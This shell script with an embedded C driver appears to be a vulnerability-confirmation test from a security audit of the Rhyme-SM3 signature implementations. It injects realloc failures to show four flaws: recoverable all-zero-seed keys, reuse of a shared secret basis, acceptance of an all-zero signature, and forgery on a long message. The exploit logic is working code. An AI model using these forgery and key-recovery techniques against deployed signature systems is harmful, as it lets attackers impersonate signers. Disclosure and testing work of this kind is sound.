#!/bin/sh
# sign-22-13: A failed candidate-owned realloc() in sm3_xof.c zero-fills XOF output
# and returns void (Ref sm3_xof.c:76-80,120-127; Opt sm3_xof.c:73-77,140-147),
# causing:
#   1. KeyGen(0) on a single 96-byte realloc failure in sig_keygen (src/sign.c:243):
#      returns 0 with pk[0..31] == 0^32; an independent attacker offline recovers the
#      exact (pk, sk) byte for byte and forges arbitrary fresh messages accepted by
#      an unfaulted verifier.
#   2. Secret-basis reuse B(0) on the 2nd (64-byte) realloc failure in sig_keygen
#      (src/keygen/kg_main.c:72): distinct nonzero public keys share the byte-identical
#      publicly known basis B(0), allowing fresh-message forgery from pk alone.
#   3. Public all-zero signature acceptance on the final 32/64/96/128-byte realloc
#      failure in sig_verify (src/sign.c:525) for any key and message.
#   4. Short-message mu (64-byte) realloc failure in sig_sign (src/sign.c:315)
#      accepted by an unfaulted verifier on a 9 KB message via sign-22-6.
# Control: Rhyme-SHAKE-128 uses allocation-free fips202.c (0 XOF reallocs).
#
# Default runs Ref Rhyme-SM3-128, Opt Rhyme-SM3-128 (-DUSE_AVX2_SM3), Ref Rhyme-SM3-256,
# and Ref Rhyme-SHAKE-128 control. Set NGCC_LONG=1 to run all 8 SM3 trees + SHAKE control.
set -u
here=$(cd "$(dirname "$0")" && pwd) || exit 2
cd "${NGCC_ROOT:-$here/..}" || exit 2
ID=sign-22-13
CC=${CC:-gcc}
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: $CC unavailable"; exit 77; }

T="sign-22/Implementations and Test_Vectors/Implementations"
bad() { echo "NOT CONFIRMED $ID: $1"; exit 1; }

# 1. Source verification across all 8 SM3 trees and all 8 SHAKE control trees
n_sm3=0
for impl in Reference_Implementation Optimized_Implementation; do
    for mode in 128 256 384 512; do
        d="$T/$impl/Rhyme-SM3/Rhyme-SM3-$mode"
        [ -d "$d" ] || bad "missing directory $d"
        grep -Fq 'uint8_t *bigger = (uint8_t *)realloc(s->cache, alloc_bytes);' "$d/sm3_xof.c" &&
            grep -Fq 'if (!bigger) return -1;' "$d/sm3_xof.c" &&
            grep -Fq 'if (xof_generate(s, need) != 0) {' "$d/sm3_xof.c" &&
            grep -Fq 'memset(out, 0, outlen);' "$d/sm3_xof.c" &&
            grep -Fq 'sm3_xof256(out, outlen, in, inlen);' "$d/rhyme_xof.c" &&
            grep -Fq 'rhyme_shake256_hash(seedbuf, sizeof seedbuf, root, SEEDBYTES);' "$d/src/sign.c" &&
            grep -Fq 'rhyme_shake256_squeeze(mu, CRHBYTES, &ks);' "$d/src/sign.c" &&
            grep -Fq 'rhyme_shake256_squeeze(rhoprime, CRHBYTES, &ks);' "$d/src/sign.c" &&
            grep -Fq 'rhyme_shake256_squeeze(c_tilde2, CTILDEBYTES, &ks);' "$d/src/sign.c" &&
            grep -Fq 'if (memcmp(c_tilde, c_tilde2, CTILDEBYTES) != 0)' "$d/src/sign.c" &&
            grep -Fq 'rhyme_shake256_hash(buf64, CRHBYTES, seed, SEEDBYTES);' "$d/src/keygen/kg_main.c" &&
            grep -Fq 'return crypto_sign_keypair(pk, sk);' "$d/SIG_AlgorithmInstance.c" &&
            grep -Fq 'sm3_bit(msg, msg_len_bits, digest);' "$d/auxfunc.c" ||
            bad "$d source differs from expected vulnerable pattern"
        n_sm3=$((n_sm3 + 1))
    done
done
[ "$n_sm3" -eq 8 ] || bad "expected 8 Rhyme-SM3 trees, checked $n_sm3"

n_shake=0
for impl in Reference_Implementation Optimized_Implementation; do
    for mode in 128 256 384 512; do
        d="$T/$impl/Rhyme-SHAKE/Rhyme-SHAKE-$mode"
        [ -d "$d" ] || bad "missing directory $d"
        grep -Fq 'shake256(out, outlen, in, inlen);' "$d/rhyme_xof.c" || bad "$d rhyme_xof.c unexpected"
        if grep -Eq '\b(malloc|calloc|realloc)\b' "$d/src/fips202.c"; then
            bad "$d/src/fips202.c unexpectedly allocates"
        fi
        n_shake=$((n_shake + 1))
    done
done
[ "$n_shake" -eq 8 ] || bad "expected 8 Rhyme-SHAKE control trees, checked $n_shake"
echo "source: unchecked realloc-to-zero pattern verified in all $n_sm3/8 Rhyme-SM3 trees; all $n_shake/8 Rhyme-SHAKE trees use allocation-free fips202.c"

tmp=$(mktemp -d) || exit 2
trap 'rm -rf -- "$tmp"' EXIT HUP INT TERM

cat > "$tmp/driver.c" <<'EOF'
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "SIG_AlgorithmInstance.h"
#include "drng.h"
#include "params.h"
#include "packing.h"
#include "rhyme_xof.h"
#include "sign.h"

int rhyme_keygen_basis(secret_basis *B, const uint8_t seed[SEEDBYTES]);

DRNG_ctx drng_algorithm;

void *__real_realloc(void *ptr, size_t size);

static int g_track = 0;
static size_t g_calls = 0;
static size_t g_fail_at = 0;       /* 1-based realloc index to fail (0 = disabled) */
static size_t g_fail_size = 0;     /* if nonzero, fail first realloc matching this exact size */
static size_t g_failed = 0;
static size_t g_failed_size = 0;
static size_t g_last_size = 0;
static size_t g_size96_calls = 0;

void *__wrap_realloc(void *ptr, size_t size) {
    if (g_track) {
        g_calls++;
        g_last_size = size;
        if (size == 96) g_size96_calls++;
        if (g_fail_at != 0 && g_calls == g_fail_at) {
            g_failed++;
            g_failed_size = size;
            return NULL;
        }
        if (g_fail_size != 0 && g_failed == 0 && size == g_fail_size) {
            g_failed++;
            g_failed_size = size;
            return NULL;
        }
    }
    return __real_realloc(ptr, size);
}

static void arm_count(void) {
    g_track = 1;
    g_calls = 0;
    g_fail_at = 0;
    g_fail_size = 0;
    g_failed = 0;
    g_failed_size = 0;
    g_last_size = 0;
    g_size96_calls = 0;
}

static void arm_fail_at(size_t idx) {
    arm_count();
    g_fail_at = idx;
}

static void arm_fail_size(size_t sz) {
    arm_count();
    g_fail_size = sz;
}

static void disarm(void) {
    g_track = 0;
}

static void seed_drng(uint8_t tag) {
    uint8_t seed[48];
    for (size_t i = 0; i < sizeof(seed); i++)
        seed[i] = (uint8_t)(tag ^ (uint8_t)(i * 37u + 13u));
    init_random_number(&drng_algorithm, seed, sizeof(seed));
}

static int is_all_zero(const uint8_t *p, size_t n) {
    for (size_t i = 0; i < n; i++)
        if (p[i] != 0) return 0;
    return 1;
}

static int make_public_zero_sig(uint8_t *sig, size_t *siglen) {
    uint8_t c_tilde[CTILDEBYTES];
    poly z1;
    poly z_rest[D_REST];
    memset(c_tilde, 0, sizeof(c_tilde));
    memset(&z1, 0, sizeof(z1));
    memset(z_rest, 0, sizeof(z_rest));
    return pack_sig(sig, siglen, c_tilde, &z1, z_rest);
}

int main(void) {
    const unsigned long long pk_cap = sig_get_pk_len_bytes();
    const unsigned long long sk_cap = sig_get_sk_len_bytes();
    const unsigned long long sn_cap = sig_get_sn_len_bytes();
    const uint8_t msg24[24] = "Rhyme-SM3-24byte-message";
    uint8_t msg24_mod[24];
    memcpy(msg24_mod, msg24, 24);
    msg24_mod[0] ^= 0x01;
    const uint8_t msg_forge[24] = "Forged-fresh-24B-message";
    uint8_t msg_forge_mod[24];
    memcpy(msg_forge_mod, msg_forge, 24);
    msg_forge_mod[23] ^= 0x01;

    uint8_t *pk1 = malloc(pk_cap), *sk1 = malloc(sk_cap);
    uint8_t *pk2 = malloc(pk_cap), *sk2 = malloc(sk_cap);
    uint8_t *sn  = malloc(sn_cap), *sn_zero = malloc(sn_cap);
    if (!pk1 || !sk1 || !pk2 || !sk2 || !sn || !sn_zero) return 2;

    unsigned long long pkl = pk_cap, skl = sk_cap, snl = sn_cap;
    size_t zero_siglen = 0;
    if (make_public_zero_sig(sn_zero, &zero_siglen) != 0) {
        fprintf(stderr, "pack_sig(0) failed\n");
        return 2;
    }

#ifdef RHYME_SHAKE_CONTROL
    uint8_t out96[96], out64[64], in32[32];
    memset(in32, 0x42, sizeof(in32));
    arm_count();
    rhyme_shake256_hash(out96, sizeof(out96), in32, sizeof(in32));
    rhyme_shake256_hash(out64, sizeof(out64), in32, sizeof(in32));
    disarm();
    size_t xof_reallocs = g_calls;

    seed_drng(0x11);
    arm_count();
    int rkg1 = sig_keygen(pk1, &pkl, sk1, &skl);
    disarm();
    size_t kg_r96 = g_size96_calls;

    seed_drng(0x22);
    int rkg2 = sig_keygen(pk2, &pkl, sk2, &skl);

    arm_count();
    int rsign = sig_sign(sk1, skl, (unsigned char *)msg24, 24, sn, &snl);
    disarm();
    size_t sign_reallocs = g_calls;

    arm_count();
    int rver_ok = sig_verify(pk1, pkl, sn, snl, (unsigned char *)msg24, 24);
    int rver_zero = sig_verify(pk1, pkl, sn_zero, zero_siglen, (unsigned char *)msg24, 24);
    disarm();
    size_t ver_reallocs = g_calls;

    printf("SHAKE-control (%s): xof_reallocs=%zu kg_r96=%zu sign_reallocs=%zu ver_reallocs=%zu "
           "pk1_zero32=%d distinct_pk=%d honest_ver=%d zero_sig_ver=%d\n",
           TREE_LABEL, xof_reallocs, kg_r96, sign_reallocs, ver_reallocs,
           is_all_zero(pk1, SEEDBYTES), memcmp(pk1, pk2, (size_t)pkl) != 0,
           rver_ok, rver_zero);

    int ok = (rkg1 == 0 && rkg2 == 0 && rsign == 0 &&
              xof_reallocs == 0 && kg_r96 == 0 && sign_reallocs == 0 && ver_reallocs == 0 &&
              !is_all_zero(pk1, SEEDBYTES) && !is_all_zero(pk2, SEEDBYTES) &&
              memcmp(pk1, pk2, (size_t)pkl) != 0 &&
              rver_ok == 0 && rver_zero != 0);
    free(pk1); free(sk1); free(pk2); free(sk2); free(sn); free(sn_zero);
    return ok ? 0 : 1;
#else
    uint8_t *pk_v = malloc(pk_cap), *sk_v = malloc(sk_cap);
    uint8_t *pk_v2 = malloc(pk_cap), *sk_v2 = malloc(sk_cap);
    uint8_t *pk_att = malloc(pk_cap), *sk_att = malloc(sk_cap);
    uint8_t *pk_b1 = malloc(pk_cap), *sk_b1 = malloc(sk_cap);
    uint8_t *pk_b2 = malloc(pk_cap), *sk_b2 = malloc(sk_cap);
    uint8_t *sk_rebuilt = malloc(sk_cap);
    uint8_t *sn_forge = malloc(sn_cap), *sn_b = malloc(sn_cap), *sn_mu0 = malloc(sn_cap);
    uint8_t *msg9k = malloc(9000);
    if (!pk_v || !sk_v || !pk_v2 || !sk_v2 || !pk_att || !sk_att ||
        !pk_b1 || !sk_b1 || !pk_b2 || !sk_b2 || !sk_rebuilt ||
        !sn_forge || !sn_b || !sn_mu0 || !msg9k) return 2;
    memset(msg9k, 0x5A, 9000);

    /* 1. Unfaulted control keys */
    seed_drng(0x11);
    int rc_h1 = sig_keygen(pk1, &pkl, sk1, &skl);
    seed_drng(0x22);
    int rc_h2 = sig_keygen(pk2, &pkl, sk2, &skl);
    unsigned long long snl1 = sn_cap;
    int rc_hs = sig_sign(sk1, skl, (unsigned char *)msg24, 24, sn, &snl1);
    int rc_hv = sig_verify(pk1, pkl, sn, snl1, (unsigned char *)msg24, 24);
    int rc_hv_mod = sig_verify(pk1, pkl, sn, snl1, msg24_mod, 24);

    /* 2. KeyGen(0): fail 1st realloc (96 B) inside sig_keygen */
    seed_drng(0xA1);
    arm_fail_at(1);
    int rc_kg0 = sig_keygen(pk_v, &pkl, sk_v, &skl);
    disarm();
    size_t kg0_failed = g_failed, kg0_sz = g_failed_size;

    /* Second victim with completely different DRBG seed also produces KeyGen(0) */
    seed_drng(0xB2);
    arm_fail_at(1);
    int rc_kg0_b = sig_keygen(pk_v2, &pkl, sk_v2, &skl);
    disarm();

    /* Independent unfaulted attacker computes KeyGen(0) offline from public algorithm */
    uint8_t zero32[SEEDBYTES];
    memset(zero32, 0, sizeof(zero32));
    secret_basis basis0;
    int rc_b0 = rhyme_keygen_basis(&basis0, zero32);
    int rc_att_kg = crypto_sign_keypair_from_basis(pk_att, sk_att, &basis0, zero32, zero32);

    int pk_zero32 = is_all_zero(pk_v, SEEDBYTES);
    int exact_pk = (memcmp(pk_v, pk_att, (size_t)pkl) == 0 && memcmp(pk_v, pk_v2, (size_t)pkl) == 0);
    int exact_sk = (memcmp(sk_v, sk_att, (size_t)skl) == 0 && memcmp(sk_v, sk_v2, (size_t)skl) == 0);

    /* Attacker signs fresh 24-byte message with recovered sk_att; unfaulted verifier checks */
    seed_drng(0xDE);
    unsigned long long snl_forge = sn_cap;
    int rc_att_sign = sig_sign(sk_att, skl, (unsigned char *)msg_forge, 24, sn_forge, &snl_forge);
    int rc_ver_forge = sig_verify(pk_v, pkl, sn_forge, snl_forge, (unsigned char *)msg_forge, 24);
    int rc_ver_forge_mod = sig_verify(pk_v, pkl, sn_forge, snl_forge, msg_forge_mod, 24);
    int rc_ver_forge_honest = sig_verify(pk1, pkl, sn_forge, snl_forge, (unsigned char *)msg_forge, 24);

    /* 3. Basis-reuse path: fail 2nd realloc (64 B) inside sig_keygen (kg_main.c:72) */
    seed_drng(0xC1);
    arm_fail_at(2);
    int rc_b1 = sig_keygen(pk_b1, &pkl, sk_b1, &skl);
    disarm();
    size_t b1_failed = g_failed, b1_sz = g_failed_size;

    seed_drng(0xC2);
    arm_fail_at(2);
    int rc_b2 = sig_keygen(pk_b2, &pkl, sk_b2, &skl);
    disarm();

    const size_t basis_off = (size_t)CRYPTO_PUBLICKEYBYTES;
    const size_t basis_len = (size_t)CRYPTO_SECRETKEYBYTES - (size_t)CRYPTO_PUBLICKEYBYTES - SEEDBYTES;
    int b_distinct_pk = (memcmp(pk_b1, pk_b2, (size_t)pkl) != 0 &&
                         !is_all_zero(pk_b1, SEEDBYTES) && !is_all_zero(pk_b2, SEEDBYTES));
    int b_same_basis = (memcmp(sk_b1 + basis_off, sk_b2 + basis_off, basis_len) == 0 &&
                        memcmp(sk_b1 + basis_off, sk_att + basis_off, basis_len) != 0);

    /* Forge under pk_b1 using only pk_b1 + B(0) derived independently under seed 0xC2 + arbitrary PRF key */
    memcpy(sk_rebuilt, pk_b1, basis_off);
    memcpy(sk_rebuilt + basis_off, sk_b2 + basis_off, basis_len);
    memset(sk_rebuilt + basis_off + basis_len, 0x5A, SEEDBYTES);
    unsigned long long snl_b = sn_cap;
    int rc_b_sign = sig_sign(sk_rebuilt, skl, (unsigned char *)msg_forge, 24, sn_b, &snl_b);
    int rc_b_ver = sig_verify(pk_b1, pkl, sn_b, snl_b, (unsigned char *)msg_forge, 24);
    int rc_b_ver_mod = sig_verify(pk_b1, pkl, sn_b, snl_b, msg_forge_mod, 24);

    /* 4. sig_verify all-zero signature acceptance via final realloc (CTILDEBYTES) failure */
    arm_count();
    int rc_z_unfaulted = sig_verify(pk1, pkl, sn_zero, zero_siglen, (unsigned char *)msg24, 24);
    disarm();
    size_t ver_n = g_calls, ver_last_sz = g_last_size;

    arm_fail_at(ver_n);
    int rc_z_faulted = sig_verify(pk1, pkl, sn_zero, zero_siglen, (unsigned char *)msg24, 24);
    disarm();
    size_t z_failed = g_failed, z_sz = g_failed_size;

    arm_count();
    int rc_z2_unfaulted = sig_verify(pk2, pkl, sn_zero, zero_siglen, (unsigned char *)msg_forge, 24);
    disarm();
    arm_fail_at(g_calls);
    int rc_z2_faulted = sig_verify(pk2, pkl, sn_zero, zero_siglen, (unsigned char *)msg_forge, 24);
    disarm();

    /* 5. Short-message mu realloc(64) failure in sig_sign accepted on 9 KB msg via sign-22-6 */
    unsigned long long snl_mu0 = sn_cap;
    arm_fail_size(CRHBYTES);
    int rc_mu0_sign = sig_sign(sk1, skl, (unsigned char *)msg24, 24, sn_mu0, &snl_mu0);
    disarm();
    size_t mu0_failed = g_failed, mu0_sz = g_failed_size;
    int rc_mu0_ver24 = sig_verify(pk1, pkl, sn_mu0, snl_mu0, (unsigned char *)msg24, 24);
    int rc_mu0_ver9k = sig_verify(pk1, pkl, sn_mu0, snl_mu0, msg9k, 9000);

    printf("%s:\n", TREE_LABEL);
    printf("  control:   kg=(%d,%d) distinct_pk=%d pk1_zero32=%d honest_ver=%d mod_ver=%d\n",
           rc_h1, rc_h2, memcmp(pk1, pk2, (size_t)pkl) != 0, is_all_zero(pk1, SEEDBYTES),
           rc_hv, rc_hv_mod);
    printf("  keygen(0): fail#1(%zuB,n=%zu) rc=%d pk[0..31]==0:%d exact_pk=%d exact_sk=%d "
           "unfaulted_ver(forge)=%d mod=%d honest_pk=%d\n",
           kg0_sz, kg0_failed, rc_kg0, pk_zero32, exact_pk, exact_sk,
           rc_ver_forge, rc_ver_forge_mod, rc_ver_forge_honest);
    printf("  basis B0:  fail#2(%zuB,n=%zu) rc=(%d,%d) distinct_nonzero_pk=%d same_B0=%d "
           "rebuilt_ver=%d mod=%d\n",
           b1_sz, b1_failed, rc_b1, rc_b2, b_distinct_pk, b_same_basis,
           rc_b_ver, rc_b_ver_mod);
    printf("  verify(0): final_realloc#%zu(%zuB,ctilde=%d) unfaulted=%d faulted=%d "
           "key2_unfaulted=%d key2_faulted=%d\n",
           ver_n, z_sz, CTILDEBYTES, rc_z_unfaulted, rc_z_faulted,
           rc_z2_unfaulted, rc_z2_faulted);
    printf("  mu->9KB:   fail(%zuB,n=%zu) sign=%d unfaulted_ver(24B)=%d unfaulted_ver(9KB)=%d\n",
           mu0_sz, mu0_failed, rc_mu0_sign, rc_mu0_ver24, rc_mu0_ver9k);

    int ok = (rc_h1 == 0 && rc_h2 == 0 && rc_hs == 0 && rc_hv == 0 && rc_hv_mod != 0 &&
              !is_all_zero(pk1, SEEDBYTES) && memcmp(pk1, pk2, (size_t)pkl) != 0 &&
              rc_kg0 == 0 && rc_kg0_b == 0 && rc_b0 == 0 && rc_att_kg == 0 &&
              kg0_failed == 1 && kg0_sz == 3 * SEEDBYTES &&
              pk_zero32 && exact_pk && exact_sk &&
              rc_att_sign == 0 && rc_ver_forge == 0 && rc_ver_forge_mod != 0 && rc_ver_forge_honest != 0 &&
              rc_b1 == 0 && rc_b2 == 0 && b1_failed == 1 && b1_sz == CRHBYTES &&
              b_distinct_pk && b_same_basis && rc_b_sign == 0 && rc_b_ver == 0 && rc_b_ver_mod != 0 &&
              ver_n >= 2 && ver_last_sz == CTILDEBYTES && z_failed == 1 && z_sz == CTILDEBYTES &&
              rc_z_unfaulted != 0 && rc_z_faulted == 0 &&
              rc_z2_unfaulted != 0 && rc_z2_faulted == 0 &&
              rc_mu0_sign == 0 && mu0_failed == 1 && mu0_sz == CRHBYTES &&
              rc_mu0_ver24 != 0 && rc_mu0_ver9k == 0);

    free(pk1); free(sk1); free(pk2); free(sk2); free(sn); free(sn_zero);
    free(pk_v); free(sk_v); free(pk_v2); free(sk_v2); free(pk_att); free(sk_att);
    free(pk_b1); free(sk_b1); free(pk_b2); free(sk_b2); free(sk_rebuilt);
    free(sn_forge); free(sn_b); free(sn_mu0); free(msg9k);
    return ok ? 0 : 1;
#endif
}
EOF

CORE="src/poly.c src/ntt.c src/ntt_tables.c src/sampler.c src/encoding.c src/packing.c \
      src/sign.c src/zpntt.c src/symmetric-shake.c rhyme_xof.c \
      src/keygen/kg_main.c src/keygen/kg_solver.c src/keygen/kg_zint.c \
      src/keygen/kg_ntt.c src/keygen/kg_primes.c \
      randombytes.c auxfunc.c drng.c SIG_AlgorithmInstance.c"

has_avx2=0
grep -qw avx2 /proc/cpuinfo 2>/dev/null && has_avx2=1

build_one() {
    impl=$1; fam=$2; mode=$3; tag=$4
    d="$T/$impl/Rhyme-$fam/Rhyme-$fam-$mode"
    extra_srcs=""
    extra_flags=""
    if [ "$fam" = "SHAKE" ]; then
        extra_srcs="src/fips202.c"
        extra_flags="-DRHYME_SHAKE_CONTROL"
    elif [ "$impl" = "Optimized_Implementation" ]; then
        extra_srcs="sm3.c sm3_xof.c simd/sm3_avx2.c"
        extra_flags="-march=native -mavx2 -DUSE_AVX2_SM3 -Wno-implicit-function-declaration"
    else
        extra_srcs="sm3.c sm3_xof.c"
    fi
    # shellcheck disable=SC2086
    (cd "$d" && "$CC" -O3 -std=c99 -w $extra_flags \
        -I. -Iinclude -Isrc/keygen \
        -DRHYME_NO_AES -DRHYME_MODE="$mode" -DOUTPUT_BLANK_TEST_VECTORS=0 \
        -DALGORITHM_INSTANCE="\"Rhyme-$fam-$mode\"" \
        -DTREE_LABEL="\"$tag\"" \
        -Wl,--wrap=realloc \
        -o "$tmp/bin_$tag" "$tmp/driver.c" $CORE $extra_srcs -lm) > "$tmp/build_$tag.log" 2>&1
}

if [ "${NGCC_LONG:-0}" = 1 ]; then
    SPECS="Reference_Implementation:SM3:128:ref_SM3_128 \
           Reference_Implementation:SM3:256:ref_SM3_256 \
           Reference_Implementation:SM3:384:ref_SM3_384 \
           Reference_Implementation:SM3:512:ref_SM3_512"
    if [ "$has_avx2" -eq 1 ]; then
        SPECS="$SPECS \
           Optimized_Implementation:SM3:128:opt_SM3_128 \
           Optimized_Implementation:SM3:256:opt_SM3_256 \
           Optimized_Implementation:SM3:384:opt_SM3_384 \
           Optimized_Implementation:SM3:512:opt_SM3_512"
    else
        echo "NOTE $ID: CPU lacks AVX2; skipping Optimized_Implementation AVX2 runtime builds"
    fi
    SPECS="$SPECS Reference_Implementation:SHAKE:128:ref_SHAKE_128"
else
    SPECS="Reference_Implementation:SM3:128:ref_SM3_128"
    if [ "$has_avx2" -eq 1 ]; then
        SPECS="$SPECS Optimized_Implementation:SM3:128:opt_SM3_128"
    else
        echo "NOTE $ID: CPU lacks AVX2; skipping Optimized_Implementation AVX2 runtime build"
    fi
    SPECS="$SPECS Reference_Implementation:SM3:256:ref_SM3_256 Reference_Implementation:SHAKE:128:ref_SHAKE_128"
fi

# Build in parallel (up to 4 jobs at a time)
set -- $SPECS
while [ $# -gt 0 ]; do
    for k in 1 2 3 4; do
        [ $# -gt 0 ] || break
        IFS=: read -r impl fam mode tag <<EOF
$1
EOF
        build_one "$impl" "$fam" "$mode" "$tag" &
        shift
    done
    wait
done

status=0
sm3_passed=0
for spec in $SPECS; do
    IFS=: read -r impl fam mode tag <<EOF
$spec
EOF
    if [ ! -x "$tmp/bin_$tag" ]; then
        cat "$tmp/build_$tag.log"
        echo "NOT CONFIRMED $ID $tag: build failed"
        status=1
        continue
    fi
    "$tmp/bin_$tag" > "$tmp/out_$tag" 2>&1
    rc=$?
    cat "$tmp/out_$tag"
    if [ "$rc" -ne 0 ]; then
        echo "NOT CONFIRMED $ID $tag: runtime check failed (rc=$rc)"
        status=1
    elif [ "$fam" = "SM3" ]; then
        sm3_passed=$((sm3_passed + 1))
    fi
done

if [ "$status" -eq 0 ] && [ "$sm3_passed" -gt 0 ]; then
    echo "ATTACK $ID Rhyme-SM3 CONFIRMED: realloc failure in sm3_xof.c yields publicly recoverable KeyGen(0) keys, B(0) basis reuse, and public all-zero signature acceptance ($sm3_passed SM3 build(s) + SHAKE control verified)"
else
    echo "NOT CONFIRMED $ID: one or more checks failed"
    status=1
fi
exit "$status"
